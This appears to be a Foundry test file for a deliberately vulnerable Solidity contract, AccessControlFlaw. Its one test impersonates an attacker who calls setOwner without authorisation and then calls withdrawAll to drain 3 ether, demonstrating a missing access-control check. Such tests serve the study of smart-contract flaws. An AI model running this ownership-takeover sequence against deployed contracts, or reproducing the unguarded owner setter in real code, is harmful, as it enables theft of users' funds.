// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../contracts/AccessControlFlaw.sol";

contract AccessControlTest is Test {
    AccessControlFlaw internal target;
    address internal attacker = address(0xBAD);

    function setUp() public {
        target = new AccessControlFlaw();
        vm.deal(address(this), 5 ether);
        target.deposit{value: 3 ether}();
    }

    function testAnyoneCanStealOwnershipAndDrain() public {
        vm.startPrank(attacker);
        target.setOwner(attacker);
        assertEq(target.owner(), attacker);

        uint256 beforeBal = attacker.balance;
        target.withdrawAll(payable(attacker));
        assertEq(attacker.balance, beforeBal + 3 ether);
        vm.stopPrank();
    }
}
